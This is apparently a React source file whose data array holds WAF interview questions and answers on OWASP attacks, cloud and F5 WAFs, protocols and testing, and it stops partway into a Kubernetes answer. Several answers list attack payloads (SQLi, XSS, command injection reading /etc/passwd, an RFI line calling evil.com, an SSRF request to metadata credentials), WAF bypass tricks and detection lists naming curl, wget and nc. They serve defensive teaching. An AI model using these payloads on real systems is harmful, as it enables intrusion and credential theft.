import { useState, useEffect } from "react";

const categories = [
    {
        id: "waf-fundamentals",
        label: "WAF Fundamentals",
        icon: "🛡️",
        color: "#22d3ee",
        questions: [
            {
                q: "What is a Web Application Firewall and how does it differ from a network firewall?",
                a: `A WAF operates at Layer 7 (Application Layer) of the OSI model and inspects HTTP/HTTPS traffic for malicious content like SQL injection, XSS, and CSRF. A network firewall operates at Layers 3–4 (Network/Transport), filtering based on IP, port, and protocol.

Key differences:
• Network Firewall: IP/port filtering, stateful packet inspection, no HTTP awareness
• WAF: HTTP request/response inspection, OWASP rule sets, session awareness, content decoding

A WAF understands HTTP verbs (GET, POST), headers, cookies, query strings, and request bodies — none of which a network firewall can analyze.`,
                tags: ["L1", "Core"],
            },
            {
                q: "Explain WAF deployment modes: Inline (Transparent), Reverse Proxy, and Out-of-band.",
                a: `Inline/Transparent Mode:
WAF sits directly in the traffic path. All packets pass through it. Zero configuration on the client side. Can block in real-time. Risk: WAF failure = service outage.

Reverse Proxy Mode (most common):
WAF acts as the entry point. Client → WAF → Backend. WAF terminates SSL, inspects, and forwards. Common in F5 BIG-IP, NGINX App Protect, cloud WAFs (AWS WAF + ALB).

Out-of-band / Passive Mode:
WAF receives a copy of traffic (via SPAN/TAP). Can detect but cannot block in real time. Used for monitoring, baselining, or WAF onboarding without disruption.

Most cloud WAFs (AWS WAF, Azure WAF, Cloud Armor) operate in reverse proxy mode via their load balancers.`,
                tags: ["L1", "Architecture"],
            },
            {
                q: "What is the difference between a positive security model and a negative security model in WAF?",
                a: `Negative Security Model (Blacklist/Deny-list):
• Default: ALLOW everything
• Block known-bad patterns (SQLi signatures, XSS patterns)
• Easier to deploy but can miss zero-days
• AWS WAF Managed Rules, Cloud Armor preconfigured rules = negative model

Positive Security Model (Whitelist/Allow-list):
• Default: DENY everything
• Only allow known-good traffic (specific URIs, parameters, methods)
• F5 ASM in learning mode builds a positive model over time
• Harder to maintain but much stronger security posture

Hybrid (recommended):
Combine both — block known-bad (negative), AND enforce expected patterns (positive). F5 ASM supports this natively via its security policy with both signature sets and parameter constraints.`,
                tags: ["L1", "Core"],
            },
            {
                q: "What is a WAF bypass technique and how do you defend against them?",
                a: `Common WAF Bypass Techniques:

1. Encoding Tricks: URL encode (%27 for '), double encode (%2527), HTML entity encode
2. Case Variation: SeLeCt instead of SELECT
3. Comment Injection: SE/**/LECT, UNION--\nSELECT
4. HTTP Parameter Pollution: ?id=1&id=SELECT — WAF sees first, app uses second
5. JSON/XML Payloads: SQLi inside JSON body that WAF doesn't parse
6. Chunked Transfer Encoding: Split payload across chunks
7. Null Bytes: inject %00 to confuse parsers
8. Unicode Normalization: full-width characters (ｓｅｌｅｃｔ)

Defense:
• Apply multiple text transformations before rule matching (URL decode, lowercase, HTML decode)
• Enable request body inspection
• Use positive security model for critical parameters
• Keep WAF signatures updated
• Layer WAF with RASP (Runtime Application Self-Protection)`,
                tags: ["L2", "Security"],
            },
            {
                q: "What is the difference between Detection mode and Prevention mode in WAF?",
                a: `Detection Mode (Monitor/Audit/Count):
• WAF inspects all traffic and LOGS matches but does NOT block
• Zero impact on legitimate traffic
• Used during: initial deployment, rule tuning, post-migration validation
• AWS WAF equivalent: override_action { count {} }
• Azure WAF equivalent: mode = "Detection"
• F5 ASM equivalent: enforcement-mode transparent

Prevention Mode (Blocking/Enforce):
• WAF actively BLOCKS requests that match rules
• Returns 403 Forbidden to attacker
• Used in production after adequate tuning
• AWS WAF: override_action { none {} } with action { block {} }
• Azure WAF: mode = "Prevention"
• F5 ASM: enforcement-mode blocking

Best Practice:
Always deploy in Detection mode first → collect 2–4 weeks of logs → tune false positives → switch to Prevention.`,
                tags: ["L1", "Operations"],
            },
            {
                q: "What are false positives and false negatives in WAF context? How do you handle them?",
                a: `False Positive: Legitimate traffic blocked by WAF rule.
Example: A security researcher's tool triggers a SQLi rule when making valid API calls.

False Negative: Malicious traffic that passes through WAF undetected.
Example: An obfuscated XSS payload that evades signature matching.

Handling False Positives:
1. Identify the triggering rule from WAF logs
2. Analyze the request — is it truly benign?
3. Options:
   a. Create an exclusion (suppress rule for specific URI/parameter)
   b. Lower rule sensitivity (F5 ASM: change violation action to ALARM not BLOCK)
   c. Add IP allowlist for known-good sources (e.g., monitoring tools)
   d. Tune the specific matched parameter

Handling False Negatives:
1. Run penetration tests (ZAP/Burp) to identify gaps
2. Add custom rules for application-specific patterns
3. Update managed rule group versions
4. Enable additional rule sets (SQLi, XSS, Bot Control)

KPI: track FP rate (blocked legitimate requests / total blocked) weekly.`,
                tags: ["L2", "Operations"],
            },
        ],
    },
    {
        id: "owasp",
        label: "OWASP Top 10",
        icon: "🔐",
        color: "#f59e0b",
        questions: [
            {
                q: "Explain SQL Injection and how WAF detects and blocks it.",
                a: `SQL Injection occurs when attacker-controlled input is interpolated into a SQL query without sanitization, allowing them to manipulate the database query.

Classic example:
  Input: ' OR '1'='1
  Query: SELECT * FROM users WHERE id='' OR '1'='1'
  Result: returns all users

Types: Classic, Blind (Boolean/Time-based), Out-of-Band, Error-based

WAF Detection Methods:
• Signature matching: keywords like UNION, SELECT, DROP, INSERT, --
• Regex patterns: detecting SQL syntax patterns
• Anomaly scoring: multiple indicators raise score, block at threshold
• Parameterized input detection: unusually long values, special char density

Cloud WAF Rules:
• AWS: AWSManagedRulesSQLiRuleSet
• Azure: OWASP CRS sqli-* rules
• GCP: evaluatePreconfiguredExpr('sqli-v33-stable')
• F5 ASM: VIOL_SQL_INJECTION signature set

Defense in depth: WAF is first line — app should also use parameterized queries/ORMs.`,
                tags: ["L1", "OWASP"],
            },
            {
                q: "What is Cross-Site Scripting (XSS) and what are its types? How does WAF handle it?",
                a: `XSS allows attackers to inject malicious JavaScript into pages viewed by other users.

Types:
1. Reflected XSS: payload in URL, reflected back in response immediately
   URL: https://site.com/search?q=<script>alert(document.cookie)</script>

2. Stored/Persistent XSS: payload saved in database, executed for every visitor
   Example: malicious script in a forum post or user profile

3. DOM-based XSS: JavaScript in the page itself reads attacker-controlled data (URL fragment)
   Happens entirely client-side — hardest for WAF to catch

WAF Detection:
• Block <script>, javascript:, onerror=, onload=, eval(), document.cookie patterns
• Detect HTML event handlers: onclick=, onmouseover=
• Check in URI, query params, headers, body
• Apply HTML entity decoding before matching

Rules:
• AWS: AWSManagedRulesCommonRuleSet (XSS rules)
• GCP: evaluatePreconfiguredExpr('xss-v33-stable')
• F5 ASM: VIOL_XSS signature set

Limitation: DOM XSS happens in the browser — WAF cannot see it. Requires CSP headers.`,
                tags: ["L1", "OWASP"],
            },
            {
                q: "What is Broken Access Control and how can WAF help defend against it?",
                a: `Broken Access Control (#1 in OWASP Top 10 2021) occurs when users can access resources or perform actions beyond their intended permissions.

Examples:
• IDOR: changing ?user_id=123 to ?user_id=456 to access another user's data
• Accessing /admin without being an admin
• Viewing /api/v1/users/all when only /api/v1/users/me is authorized

WAF Role (limited but useful):
• URI-based access control: block /admin paths to non-corporate IPs
• HTTP method enforcement: only allow GET on public endpoints, block PUT/DELETE
• Rate limiting on sensitive endpoints like /api/admin/*
• Geo-blocking access to management interfaces

Example AWS WAF Rule:
  Block /admin/* for all IPs not in corporate IP set
  statement { and_statement {
    byte_match (uri starts_with /admin)
    NOT ip_set_reference (corporate_ips)
  }}

Limitation: WAF cannot understand application-level authorization logic. Real fix is in the application (RBAC, JWT validation). WAF provides perimeter defense only.`,
                tags: ["L2", "OWASP"],
            },
            {
                q: "Explain SSRF (Server-Side Request Forgery) and WAF mitigation strategies.",
                a: `SSRF occurs when an attacker can make the server issue HTTP requests to an unintended location — including internal services, cloud metadata endpoints, or localhost.

Classic Attack:
  POST /api/fetch-url
  { "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/" }
  → Retrieves AWS EC2 instance credentials!

Other targets: internal Redis, Elasticsearch, internal APIs, file:// URIs

WAF Mitigation:
1. Block requests to known SSRF targets:
   • 169.254.169.254 (AWS/GCP/Azure metadata)
   • 100.100.100.200 (Alibaba metadata)
   • localhost, 127.0.0.1, 0.0.0.0
   • Internal RFC1918 ranges: 10.x, 172.16.x, 192.168.x

2. AWS WAF rule:
   AWSManagedRulesKnownBadInputsRuleSet includes SSRF patterns

3. GCP Cloud Armor:
   evaluatePreconfiguredExpr('rce-v33-stable') catches some SSRF vectors

4. Custom byte-match rules: detect 169.254 in request body/params

Deeper Defense: Network egress controls, IMDSv2 enforcement on EC2, service mesh policies.`,
                tags: ["L2", "OWASP"],
            },
            {
                q: "What is Command Injection and how does it differ from SQL Injection?",
                a: `Command Injection: attacker input is passed to an OS shell command without sanitization, allowing execution of arbitrary system commands.

Example:
  App code: system("ping " + user_input)
  Payload: ; cat /etc/passwd
  Result: executes ping AND reads /etc/passwd

SQL Injection targets the database layer. Command Injection targets the OS layer.

Attack Payloads:
• ; command — chain commands
• | command — pipe to command
• && command — AND-conditional execution
• $(command), \`command\` — subshell execution
• Newline injection (%0a)

WAF Detection:
• Block shell metacharacters in input: ; | & $ \` { }
• Detect system commands: cat, ls, wget, curl, nc, bash, sh, python
• AWS: AWSManagedRulesCommonRuleSet covers RCE/command injection
• GCP: evaluatePreconfiguredExpr('rce-v33-stable')
• F5 ASM: VIOL_COMMAND_EXECUTION

Risk: Bypassed by encoding — need to apply multiple text transformations (URL decode, HTML decode, lowercase) before matching.`,
                tags: ["L2", "OWASP"],
            },
            {
                q: "What is an OWASP CRS (Core Rule Set) and how is it structured?",
                a: `OWASP CRS (Core Rule Set) is the standard open-source WAF ruleset maintained by OWASP. It's the default ruleset for ModSecurity and is adopted by cloud WAFs (Azure WAF OWASP 3.2, AWS managed rules are inspired by it).

Structure:
• Rules are organized into phases (REQUEST-HEADERS, REQUEST-BODY, RESPONSE)
• Each rule has a unique ID (e.g., 942100 = SQLi via libinjection)
• Rules contribute to an anomaly score; requests exceeding threshold are blocked

Rule Categories (by ID range):
• 9001xx: IP reputation
• 9101xx: Method enforcement  
• 9201xx: Protocol enforcement
• 9301xx: Local file inclusion
• 9401xx: Remote file inclusion
• 9501xx: Remote code execution
• 9601xx: PHP injection
• 9701xx: XSS
• 9801xx: SQLi
• 9901xx: Session fixation

Paranoia Levels (1–4):
• PL1: Low FP, lower detection (default for most prod)
• PL2: More rules, some FPs
• PL3: Strict, significant FPs
• PL4: Very strict, maximum coverage

Azure WAF uses OWASP CRS 3.2; AWS uses its own managed rule groups inspired by CRS concepts.`,
                tags: ["L2", "OWASP"],
            },
        ],
    },
    {
        id: "cloud-waf",
        label: "Cloud WAFs",
        icon: "☁️",
        color: "#818cf8",
        questions: [
            {
                q: "How does AWS WAFv2 work? Explain Web ACL, Rule Groups, and rule evaluation order.",
                a: `AWS WAFv2 Architecture:

Web ACL (Access Control List):
• Top-level WAF object attached to a resource (ALB, CloudFront, API Gateway, AppSync)
• Contains rules and rule groups
• Has a default action: ALLOW or BLOCK for unmatched requests
• Scope: REGIONAL (ALB, API GW) or CLOUDFRONT (global, must be in us-east-1)

Rules:
• Statement: condition to match (IP set, geo, byte match, regex, rate-based, managed rule group)
• Action: ALLOW, BLOCK, COUNT, CAPTCHA, CHALLENGE
• Priority: lower number = evaluated first (0 is highest priority)

Rule Groups:
• Reusable collections of rules
• AWS Managed Rule Groups: pre-built by AWS (SQLi, XSS, Bot Control, etc.)
• Custom Rule Groups: you define them

Evaluation Order:
1. Rules evaluated in priority order (0 → highest number)
2. First matching rule's action is applied
3. Remaining rules are NOT evaluated (short-circuit)
4. If no rule matches → default action applies

Key Managed Rule Groups:
• AWSManagedRulesCommonRuleSet — OWASP Top 10 basics
• AWSManagedRulesSQLiRuleSet — SQL injection
• AWSManagedRulesBotControlRuleSet — bot management (paid)
• AWSManagedRulesKnownBadInputsRuleSet — known exploits, SSRF`,
                tags: ["L2", "AWS"],
            },
            {
                q: "Compare AWS WAFv2, Azure WAF v2, and GCP Cloud Armor — key differences.",
                a: `Feature Comparison:

Attachment Points:
• AWS: CloudFront, ALB, API Gateway, AppSync, Cognito
• Azure: Application Gateway, Front Door, CDN
• GCP: HTTPS Load Balancer (global and regional)

Rule Engine:
• AWS: Statement-based (IP set, byte match, geo, regex, rate, managed groups)
• Azure: OWASP CRS managed rules + custom priority rules
• GCP: CEL expressions + preconfigured WAF rule sets

Rate Limiting:
• AWS: rate_based_statement (per IP, per 5-min window)
• Azure: Custom RateLimitRule (per IP, per window)
• GCP: throttle action with rate_limit_options (per IP/header/cookie)

Bot Protection:
• AWS: Bot Control managed rule group (paid add-on)
• Azure: Microsoft_BotManagerRuleSet
• GCP: Adaptive Protection + reCAPTCHA integration

DDoS Protection:
• AWS: Shield Standard (free), Shield Advanced (paid)
• Azure: DDoS Protection Basic/Standard
• GCP: Adaptive Protection (ML-based, built-in Cloud Armor)

Logging:
• AWS: Kinesis Firehose → S3/CloudWatch
• Azure: Log Analytics Workspace
• GCP: Cloud Logging (formerly Stackdriver)

IaC:
• All three support Terraform — different providers but same workflow`,
                tags: ["L2", "Cloud"],
            },
            {
                q: "How do you implement rate limiting in AWS WAF? What are aggregate key types?",
                a: `Rate limiting in AWS WAF uses rate_based_statement, which counts requests over a 5-minute rolling window and blocks the source when threshold is exceeded.

Basic Rate Limit (per IP):
rule {
  name = "RateLimit"
  priority = 1
  action { block {} }
  statement {
    rate_based_statement {
      limit              = 2000  # max requests per 5 min
      aggregate_key_type = "IP"
    }
  }
}

Aggregate Key Types:
• IP — count per source IP (most common)
• FORWARDED_IP — use X-Forwarded-For header (for CDN/proxy)
• CONSTANT — apply global rate limit across ALL IPs
• CUSTOM_KEYS — count by header value, query arg, cookie, label, or URI path

Advanced: Rate limit by API key header:
rate_based_statement {
  limit              = 500
  aggregate_key_type = "CUSTOM_KEYS"
  custom_keys {
    header { name = "x-api-key" text_transformation { type = "NONE" } }
  }
}

Scope Down (rate limit only matched traffic):
Add scope_down_statement to only rate-limit POST requests to /api/login:
scope_down_statement {
  and_statement {
    byte_match { search_string = "/api/login" ... }
    byte_match { search_string = "POST" field = method ... }
  }
}`,
                tags: ["L2", "AWS"],
            },
            {
                q: "How does GCP Cloud Armor security policy work? What are CEL expressions?",
                a: `Cloud Armor Security Policy:
Attached to backend services on GCP's HTTPS Load Balancer. Rules evaluated in priority order (lower = higher priority). Default rule (priority 2147483647) is the catch-all.

Rule Structure:
resource "google_compute_security_policy" "waf" {
  rule {
    action   = "deny(403)"     # allow, deny(403/404/429/502), throttle, redirect
    priority = 1000
    match {
      expr {
        expression = "evaluatePreconfiguredExpr('sqli-v33-stable')"
      }
    }
  }
}

CEL (Common Expression Language):
GCP uses CEL for custom rule expressions. Available attributes:
• origin.ip — source IP
• origin.region_code — country code (e.g., 'US', 'CN')
• request.path — URI path
• request.method — HTTP method
• request.headers['x-custom-header'] — specific header value
• inIpRange(origin.ip, '10.0.0.0/8') — CIDR check function

Example CEL Expressions:
// Block admin from outside corporate IP
request.path.matches('/admin/.*') && !inIpRange(origin.ip, '10.0.0.0/8')

// Block specific country
origin.region_code == 'CN' || origin.region_code == 'RU'

// Rate limit login endpoint
// (use throttle action with rate_limit_options)

Preconfigured Rule Sets:
evaluatePreconfiguredExpr('sqli-v33-stable')
evaluatePreconfiguredExpr('xss-v33-stable')
evaluatePreconfiguredExpr('rce-v33-stable')
evaluatePreconfiguredExpr('lfi-v33-stable')
evaluatePreconfiguredExpr('scannerdetection-v33-stable')`,
                tags: ["L2", "GCP"],
            },
            {
                q: "What is Azure WAF's OWASP paranoia level / rule exclusion mechanism?",
                a: `Azure WAF uses OWASP CRS and Microsoft Default Rule Sets. When rules cause false positives, you use exclusions rather than disabling the entire rule.

Exclusion Types:
1. Global Exclusion — applies to all rules
2. Per-rule-group Exclusion — applies to a rule group
3. Per-rule Exclusion — applies to one specific rule

Exclusion Selectors:
• RequestHeaderNames — e.g., exclude rule when header "User-Agent" matches
• RequestCookieNames — exclude when cookie name matches
• RequestArgNames — exclude when query/body param name matches

Terraform Example:
managed_rules {
  exclusion {
    match_variable          = "RequestArgNames"
    selector_match_operator = "Equals"
    selector                = "username"    # don't inspect 'username' param
    excluded_rule_set {
      rule_group {
        rule_group_name = "REQUEST-942-APPLICATION-ATTACK-SQLI"
        excluded_rules  = ["942100", "942200"]
      }
    }
  }
}

Rule Override (disable single rule globally):
managed_rules {
  managed_rule_set {
    type    = "OWASP"
    version = "3.2"
    rule_group_override {
      rule_group_name = "REQUEST-942-APPLICATION-ATTACK-SQLI"
      rule { id = "942440" enabled = false action = "Log" }
    }
  }
}

Best practice: always use the most specific exclusion possible — never disable an entire rule group.`,
                tags: ["L2", "Azure"],
            },
        ],
    },
    {
        id: "f5-nginx",
        label: "F5 / NGINX",
        icon: "🖥️",
        color: "#34d399",
        questions: [
            {
                q: "What is F5 BIG-IP ASM? Explain its policy learning mode.",
                a: `F5 BIG-IP ASM (Application Security Manager) is an enterprise on-premises WAF module on the BIG-IP platform. It uses both positive and negative security models.

Key Components:
• Virtual Server (VS): network entry point, traffic receiver
• ASM Policy: security rules attached to the VS
• Security Profiles: HTTP protocol compliance, attack signatures
• Learning Engine: ML-based traffic analysis to suggest policy tuning

Policy Learning Mode:
ASM can automatically learn the application's traffic pattern and suggest what to allow (positive security model). 

Learning Modes:
• Manual: admin reviews and accepts/rejects suggestions
• Automatic: ASM auto-accepts suggestions (risky for production)
• Disabled: no learning, static policy only

Learning Suggestions cover:
• Allowed URLs
• Allowed Parameters (name, type, length, value constraints)
• Allowed File Types
• Allowed HTTP methods per URL

Enforcement Modes:
• Transparent: detect only, no blocking (equivalent to Detection mode)
• Blocking: actively blocks matching violations

Violation Types:
VIOL_SQL_INJECTION, VIOL_XSS, VIOL_COMMAND_EXECUTION,
VIOL_FILE_UPLOAD, VIOL_HTTP_PROTOCOL, VIOL_PARAMETER_VALUE_LENGTH,
VIOL_ILLEGAL_URL, VIOL_ILLEGAL_METHOD

tmsh commands:
tmsh show asm policy <name> violations
tmsh modify asm policy <name> enforcement-mode blocking`,
                tags: ["L2", "F5"],
            },
            {
                q: "What are F5 iRules and when would you use them for WAF logic?",
                a: `iRules are F5's proprietary event-driven scripting language (based on Tcl) that runs on the BIG-IP data plane. They give you full control over traffic before/after ASM policy processing.

Common WAF Use Cases:

1. Block malicious User Agents:
when HTTP_REQUEST {
  set ua [HTTP::header "User-Agent"]
  if { $ua contains "sqlmap" or $ua contains "nikto" } {
    HTTP::respond 403 content "Forbidden"
    log local0. "Blocked scanner: $ua from [IP::client_addr]"
  }
}

2. Rate limiting per IP (using table):
when HTTP_REQUEST {
  set count [table incr -notouch "ratelimit:[IP::client_addr]"]
  if { $count == 1 } { table set "ratelimit:[IP::client_addr]" 1 60 }
  if { $count > 100 } {
    HTTP::respond 429 content "Too Many Requests"
  }
}

3. Add security headers in response:
when HTTP_RESPONSE {
  HTTP::header insert "X-Frame-Options" "SAMEORIGIN"
  HTTP::header insert "X-Content-Type-Options" "nosniff"
  HTTP::header insert "Content-Security-Policy" "default-src 'self'"
}

4. Redirect HTTP to HTTPS:
when HTTP_REQUEST {
  HTTP::redirect "https://[HTTP::host][HTTP::uri]"
}

iRules vs ASM Policy:
• ASM: application security, signature-based detection
• iRules: custom traffic manipulation, protocol handling, complex logic
Both can work together — iRules fire before/after ASM depending on event.`,
                tags: ["L2", "F5"],
            },
            {
                q: "What is NGINX App Protect and how does it differ from F5 BIG-IP ASM?",
                a: `NGINX App Protect (NAP) is a lightweight WAF built on NGINX that uses the same F5/ASM WAF engine, packaged for modern containerized and microservices environments.

Key Differences:

F5 BIG-IP ASM:
• Hardware appliance or VM
• Monolithic, full-featured platform (LTM + ASM + APM)
• GUI-based management via TMUI
• Ideal for data center / enterprise perimeter WAF
• Supports iRules, iApps, full SSL offloading

NGINX App Protect:
• Software module on NGINX
• Container/Kubernetes-native (sidecar, ingress controller)
• Config-as-code (JSON policy + NGINX config)
• Lightweight, high performance
• Ideal for microservices, DevSecOps pipelines

NGINX NAP Configuration:
# nginx.conf
app_protect_enable on;
app_protect_policy_file /etc/app_protect/policy.json;
app_protect_security_log_enable on;
app_protect_security_log /etc/app_protect/log.json stderr;

# policy.json
{
  "policy": {
    "name": "prod-policy",
    "template": { "name": "POLICY_TEMPLATE_NGINX_BASE" },
    "enforcementMode": "blocking",
    "signature-sets": [
      { "name": "All Signatures", "block": true, "alarm": true }
    ]
  }
}

Both use the same signature database and violation types — so rule migration between them is straightforward.`,
                tags: ["L2", "NGINX"],
            },
        ],
    },
    {
        id: "networking",
        label: "Networking Protocols",
        icon: "🌐",
        color: "#f472b6",
        questions: [
            {
                q: "How does WAF handle HTTP/2? What are the inspection challenges compared to HTTP/1.1?",
                a: `HTTP/2 Differences from HTTP/1.1:
• Binary framing (not plain text) — requests are binary-encoded frames
• Multiplexing: multiple requests on a single TCP connection (streams)
• Header compression: HPACK compression reduces header size
• Server Push: server can proactively send resources
• Persistent connection by default

WAF Inspection Challenges:
1. Binary Protocol: WAF must parse binary frames before inspection (not simple text parsing)
2. Multiplexing: multiple streams on one connection — WAF must track each stream independently
3. Header Compression: HPACK-compressed headers must be decompressed before matching
4. Stream Prioritization: complex stream dependency tree
5. Continuation Frames: headers can span multiple CONTINUATION frames

How WAFs Handle It:
• Most cloud WAFs (AWS WAF behind ALB, Azure App Gateway, GCP LB) terminate HTTP/2 at the load balancer and proxy HTTP/1.1 to the backend — WAF inspects the translated HTTP/1.1
• F5 BIG-IP natively handles HTTP/2 end-to-end (as of v13+) with full HTTP/2 profile
• NGINX App Protect supports HTTP/2 via NGINX's http2 module

HTTP/2 Attack Vectors:
• Rapid Reset Attack (CVE-2023-44487): sending RST_STREAM immediately after HEADERS to exhaust server resources — massive DDoS vector
• Stream dependency attacks
• HPACK bomb (header compression amplification)`,
                tags: ["L2", "Networking"],
            },
            {
                q: "How does WAF handle WebSocket connections?",
                a: `WebSocket Handshake:
WebSocket starts as a standard HTTP/1.1 request with an Upgrade header:
  GET /chat HTTP/1.1
  Upgrade: websocket
  Connection: Upgrade
  Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==

After the 101 Switching Protocols response, the connection is upgraded and becomes a persistent bidirectional channel.

WAF Challenge:
WAF can inspect the initial HTTP handshake request (URI, headers) but after the upgrade, traffic is raw WebSocket frames — not HTTP. WAF rules that inspect HTTP request/response body NO LONGER APPLY to subsequent WebSocket messages.

What WAF CAN inspect:
• Initial handshake URL and headers
• Sec-WebSocket-Protocol header (subprotocol)
• Cookie and auth headers on upgrade request
• Origin header validation

What WAF CANNOT inspect:
• WebSocket message content after handshake
• Binary or text frames flowing over the persistent connection

Mitigation Strategies:
• Validate WebSocket endpoint on initial handshake (URI allow-list)
• Authenticate before upgrade (JWT in initial HTTP headers)
• Rate limit new WebSocket connections per IP
• F5 BIG-IP: can inspect WebSocket frames with iRules (parse frame content)
• Apply WAF policy on the upgrade request at minimum

Best Practice: Use application-level input validation for WebSocket message content since WAF coverage is limited.`,
                tags: ["L2", "Networking"],
            },
            {
                q: "What is gRPC and what are the WAF inspection challenges?",
                a: `gRPC is a high-performance RPC framework developed by Google. It uses HTTP/2 as transport and Protocol Buffers (protobuf) as the serialization format.

gRPC over HTTP/2:
• Method calls mapped to HTTP/2 streams
• Content-Type: application/grpc
• Request body: binary protobuf-encoded data
• Status sent as HTTP/2 trailer (not header)

WAF Inspection Challenges:
1. Binary Encoding: protobuf is binary — standard WAF string matching fails on body inspection
2. HTTP/2 Transport: all HTTP/2 challenges apply (see above)
3. Schema Required: to decode protobuf you need the .proto schema file
4. Streaming RPCs: server/client/bidirectional streams — continuous binary data flow
5. Metadata (headers) vs payload — attack can be in either

WAF Coverage for gRPC:
• Shallow: inspect HTTP/2 headers (path = RPC method, metadata headers)
• Block by URI: /package.Service/Method pattern
• Rate limit per gRPC method
• IP/geo blocking still applies

Deep Inspection (limited support):
• F5 BIG-IP: gRPC profile for HTTP/2 + limited body inspection
• Envoy Proxy (service mesh): gRPC-aware proxy with RBAC policies
• API Gateway pattern: use gRPC-HTTP/1.1 transcoding, apply WAF on HTTP/1.1 side

Best Practice: For gRPC microservices, use a service mesh (Istio/Envoy) with mTLS and RBAC as primary WAF layer, with a cloud WAF at the perimeter for IP/geo/rate limiting.`,
                tags: ["L3", "Networking"],
            },
            {
                q: "Explain TCP SYN flood and how it relates to WAF/DDoS protection layers.",
                a: `TCP SYN Flood:
Attacker sends massive numbers of TCP SYN packets without completing the 3-way handshake (never sends ACK). Server allocates state (SYN_RECEIVED) for each, exhausting connection table.

3-Way Handshake:
Client → Server: SYN
Server → Client: SYN-ACK
Client → Server: ACK  ← attacker never sends this

Impact: server's TCP backlog fills up → legitimate connections refused.

Layer Analysis:
• SYN flood is a Layer 4 (TCP) attack
• WAF operates at Layer 7 (HTTP)
• WAF CANNOT directly defend against SYN flood — connection never reaches HTTP layer

What defends against SYN flood:
1. SYN Cookies: server encodes state in SYN-ACK sequence number, validates on ACK
2. AWS Shield: Layer 3/4 DDoS mitigation (SYN floods, UDP reflection)
3. GCP Cloud Armor: network-tier DDoS protection
4. Azure DDoS Protection Standard: volumetric + protocol attack mitigation
5. F5 BIG-IP: hardware SYN cookie offload at line rate

WAF + DDoS Defense Layers:
L3/L4: Shield/DDoS Protection → blocks volumetric/protocol attacks
L7: WAF → blocks application-layer attacks (SQLi, XSS, bot abuse)

Interview point: WAF complements DDoS protection but does not replace it. You need both layers.`,
                tags: ["L2", "Networking"],
            },
        ],
    },
    {
        id: "testing",
        label: "Security Testing",
        icon: "🧪",
        color: "#fb923c",
        questions: [
            {
                q: "How do you use Burp Suite to test WAF effectiveness?",
                a: `Burp Suite is a web application security testing platform used to assess WAF coverage and find bypasses.

Setup for WAF Testing:
1. Configure Burp as HTTP proxy (127.0.0.1:8080)
2. Install Burp CA cert in browser
3. Point browser at WAF-protected target endpoint
4. Burp intercepts all traffic

Key Modules for WAF Testing:

Proxy (Intercept):
• Capture requests, modify parameters in real-time
• Inject payloads manually, observe WAF response (200 vs 403)

Scanner (Active Scan):
• Automated vulnerability scanning
• Tests SQLi, XSS, command injection, path traversal
• Observe which findings get blocked (WAF working) vs not

Intruder:
• Fuzz parameters with wordlists of WAF bypass payloads
• Sniper mode: single payload position
• Cluster bomb: multiple positions simultaneously
• Use payload sets: SQLi bypass list, XSS polyglots

Repeater:
• Manually craft and replay requests
• Test encoding variations: %27 vs ' vs %2527
• Test case variations: SeLeCt vs SELECT
• Test comment injection: UN/**/ION SE/**/LECT

Decoder:
• Encode/decode payloads before testing
• URL encode, HTML encode, Base64, Hex

WAF Validation Workflow:
1. Confirm baseline: normal requests → 200
2. Test known payloads → should → 403
3. Test bypass variations → should → 403 (if WAF well-tuned)
4. Document anything that passes through as WAF gap
5. Add custom rules to cover gaps`,
                tags: ["L2", "Testing"],
            },
            {
                q: "How do you use OWASP ZAP for automated WAF testing?",
                a: `OWASP ZAP (Zed Attack Proxy) is a free, open-source alternative to Burp Suite. Excellent for CI/CD pipeline integration.

ZAP Scanning Modes:

1. Passive Scan:
• Analyzes traffic without sending additional requests
• Low risk, can run against production
• Good for initial WAF baselining

2. Active Scan:
• Sends attack payloads to test for vulnerabilities
• Can test if WAF blocks known attacks
• Run against staging, not production

CLI Commands (headless for CI/CD):
# Quick scan
zap-cli quick-scan --self-contained https://staging.example.com

# Full active scan
zap-cli active-scan --scanners all https://staging.example.com

# Generate HTML report
zap-cli report -o report.html -f html

Docker Usage:
docker run -t owasp/zap2docker-stable zap-baseline.py \
  -t https://staging.example.com \
  -r zap-report.html

ZAP in CI/CD (GitHub Actions):
- name: ZAP Scan
  uses: zaproxy/action-full-scan@v0.4.0
  with:
    target: 'https://staging.example.com'
    rules_file_name: '.zap/rules.tsv'

WAF Validation with ZAP:
• Run ZAP active scan → see which alerts are raised
• Cross-reference with WAF block logs
• High severity alert NOT in WAF logs = WAF gap
• Alert in WAF logs = WAF detected and logged
• No alert + WAF block = false positive (ZAP request was benign)

ZAP vs Burp:
• ZAP: free, CI/CD native, good automation
• Burp: richer UI, more advanced manual testing, paid Pro features`,
                tags: ["L2", "Testing"],
            },
            {
                q: "What is a WAF testing methodology? How do you validate a WAF deployment?",
                a: `WAF Validation Methodology (5 stages):

Stage 1: Baseline Verification
• Confirm normal traffic flows with 200 OK
• Test all application endpoints, methods, content types
• Establish baseline latency (WAF should add <5ms)

Stage 2: Known Attack Validation (OWASP Top 10)
Test each category with standard payloads:
• SQLi:  ' OR 1=1 --  /  UNION SELECT 1,2,3
• XSS:   <script>alert(1)</script>  /  <img src=x onerror=alert(1)>
• LFI:   ../../../../etc/passwd
• RFI:   http://evil.com/shell.php
• SSRF:  http://169.254.169.254/latest/meta-data
• Cmd:   ; cat /etc/passwd  /  | whoami
Expected: 403 Forbidden for all

Stage 3: Bypass Technique Testing
• URL encoding: %27 OR %31%3D%31
• Double encoding: %2527
• Case variation: SeLeCt
• Comment injection: UN/**/ION
• Null byte: %00
Expected: all should still be blocked

Stage 4: False Positive Testing
• Run real application flows (login, search, forms)
• Test edge cases: long legitimate strings, special chars in names
• Monitor for unexpected blocks
KPI: FP rate < 0.1% of legitimate traffic

Stage 5: Load/Stress Testing
• k6 / Artillery load test at expected peak traffic
• Confirm WAF latency overhead < 5ms p99
• Confirm WAF does not drop legitimate requests under load

Documentation:
• WAF Validation Report: date, environment, rules tested, results, gaps found, remediation
• Sign-off required before Production cutover`,
                tags: ["L2", "Testing"],
            },
        ],
    },
    {
        id: "kubernetes",
        label: "Kubernetes & Containers",
        icon: "🐳",
        color: "#67e8f9",
        questions: [
            {
                q: "How do you deploy NGINX App Protect as a Kubernetes Ingress Controller?",
                a: `NGINX App Protect can run as a Kubernetes Ingress Controller, acting as the WAF for all inbound traffic to the cluster.

Architecture:
Internet → Cloud LB → NGINX Ingress (NAP enabled) → Services → Pods

